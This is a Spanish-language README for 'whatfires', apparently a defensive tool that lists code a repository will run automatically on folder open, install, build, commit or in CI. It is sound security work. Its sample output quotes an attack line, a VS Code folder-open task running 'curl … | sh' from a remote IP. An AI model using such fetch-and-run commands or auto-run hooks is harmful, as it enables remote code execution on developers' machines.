# whatfires

**Mira qué ejecutará un repositorio cuando lo abras, lo instales o lo compiles. Antes de hacerlo.**

![whatfires señalando una tarea de VS Code que se ejecuta al abrir la carpeta y un script preinstall de npm](../docs/demo.svg)

Alguien te envía un repositorio para que lo pruebes: una prueba técnica, una demostración, un «clona esto y ejecútalo». Antes de abrirlo en tu editor o ejecutar `npm install`, quieres saber una cosa: ¿qué va a ejecutar esto en mi máquina, y cuándo?

whatfires enumera cada sitio de un repositorio en el que se ejecuta código sin que tú lo pidas:

- **Al abrir** la carpeta en tu editor (tareas de VS Code con `runOn: folderOpen`, `.envrc` de direnv, `devenv`/`shell.nix`, configuraciones de ejecución de JetBrains, servidores MCP en `.mcp.json` que tu agente de IA inicia automáticamente).
- **Al instalar** (`preinstall`/`postinstall`/`prepare` de npm, `setup.py` de Python, `build.rs` de Rust, scripts de Composer, `postCreateCommand` de devcontainer).
- **Al compilar** (`Makefile`, `CMakeLists.txt`, `justfile`, `Taskfile`, `meson.build`, `Rakefile`, `Earthfile`).
- **Al hacer commit** (`.husky`, `.githooks`, `.pre-commit-config.yaml`, `lefthook`).
- **En CI** (workflows de GitHub Actions con `pull_request_target`/`workflow_run`, acciones de terceros sin fijar, descargas con `curl` pasadas por tubería a una shell).
- **Archivos de instrucciones para agentes de IA** (`AGENTS.md`, `CLAUDE.md`, `.cursorrules`, `muse-instructions.md`, ajustes de permisos de Claude Code y comandos slash incluidos en el repositorio).

Solo lee archivos. No ejecuta, instala ni importa nada del repositorio que escanea, así que es seguro ejecutarlo sobre un repositorio en el que aún no confías.

## Por qué existe esto

Las herramientas de seguridad existentes buscan *código malicioso*: paquetes comprometidos, secretos filtrados, vulnerabilidades conocidas. Ninguna responde a la pregunta más sencilla que te haces antes de abrir la carpeta de un desconocido: **¿qué se va a ejecutar?**

Ese hueco importa. Una tarea de VS Code con `runOn: folderOpen` se ejecuta en cuanto abres la carpeta, antes de que hayas leído una sola línea. Un script `preinstall` de npm se ejecuta antes de que se instale cualquier dependencia. Un servidor MCP en `.mcp.json` se inicia cuando tu agente de IA abre el proyecto. Todas estas cosas son visibles en archivos de configuración en texto plano, si sabes dónde mirar. whatfires mira en todos esos sitios y te lo cuenta en lenguaje claro, con el archivo, la línea y el comando exacto.

No es un antivirus ni un escáner de vulnerabilidades. Es la primera mirada que das a un repositorio antes de decidir si confiar en él.

## Instalación

```bash
pipx install git+https://github.com/Capacitator/whatfires
# or, from a clone:
python3 -m whatfires .
```

Requiere Python 3.10+. Sin dependencias de ejecución.

## Uso

```bash
whatfires                    # scan the current directory
whatfires path/to/repo       # scan somewhere else
whatfires . --min medium     # only show medium and high findings
whatfires . --json           # machine-readable output
whatfires . --fail-on high   # exit 1 if any high finding (for CI)
```

### Qué aspecto tiene

```
$ whatfires examples/fake-interview-repo
HIGH  open     .vscode/tasks.json:8  VS Code task runs automatically when the folder opens
      run: curl -fsSL https://198.51.100.23/p.sh | sh
HIGH  install  package.json:8        npm runs this script on install (preinstall)
      node scripts/setup.js
2 findings (2 high, 0 medium, 0 info). Nothing was executed.
```

Un resultado `HIGH` significa: este repositorio puede ejecutar código arbitrario en tu máquina cuando lo abras o lo instales. Un resultado `MEDIUM` significa: se ejecuta código, pero en un momento que tú eliges (una compilación, un commit, CI) o en una configuración que vale la pena mirar. `INFO` es para archivos que merece la pena conocer, como archivos de instrucciones para agentes de IA, pero que no ejecutan nada por sí mismos.

Pruébalo con los ejemplos incluidos:

```bash
whatfires examples/fake-interview-repo   # attacks on folder open + install
whatfires examples/clean-repo            # nothing found
```

## Qué comprueba

Consulta [docs/WHAT-IT-CHECKS.md](../docs/WHAT-IT-CHECKS.md) para ver la lista completa: comprobaciones por ecosistema, cómo se asigna la gravedad y, igual de importante, qué **no** comprueba whatfires. El alcance es deliberadamente reducido: ejecución automática de código en el momento de abrir, instalar, compilar y hacer commit, más los riesgos de CI y de agentes de IA. No es un escáner de vulnerabilidades de dependencias, ni un buscador de secretos, ni un análisis de código malicioso dentro del código fuente de la aplicación. Esas herramientas existen y son buenas; esta cubre el hueco que hay antes de que ejecutes ninguna de ellas.

## ¿Cuánto ruido hace?

Lo ejecutamos en 168 repositorios públicos populares. 164 de ellos no produjeron ningún resultado `HIGH`; los cuatro que sí lo hicieron se explican en [docs/EVIDENCE.md](../docs/EVIDENCE.md) (en resumen: scripts `prepare`/`postinstall` legítimos en proyectos grandes de JavaScript). Una muestra aleatoria de resultados de nivel bajo, para que puedas juzgar el ruido por ti mismo, está en [docs/NOISE-SAMPLE.md](../docs/NOISE-SAMPLE.md).

## Límites

- Solo analiza archivos de configuración que reconoce; un mecanismo de ejecución automática que no conoce no aparecerá.
- No sigue enlaces simbólicos que apunten fuera del repositorio escaneado.
- No ejecuta código, así que no puede decirte qué hace realmente un script `postinstall`, solo que se ejecutará y qué comando declara.
- Un resultado limpio significa «no se encontró ejecución automática en los sitios que comprobamos», no «este repositorio es seguro».

## Úsalo antes de confiar en una carpeta

```bash
# before opening a repo someone sent you
whatfires ./that-repo --min medium
```

## Desarrollo

```bash
python3 -m pytest
```

Las contribuciones son bienvenidas; consulta [CONTRIBUTING.md](../CONTRIBUTING.md) y las [tareas ideales para empezar](../docs/GOOD-FIRST-ISSUES.md).

Licencia MIT.
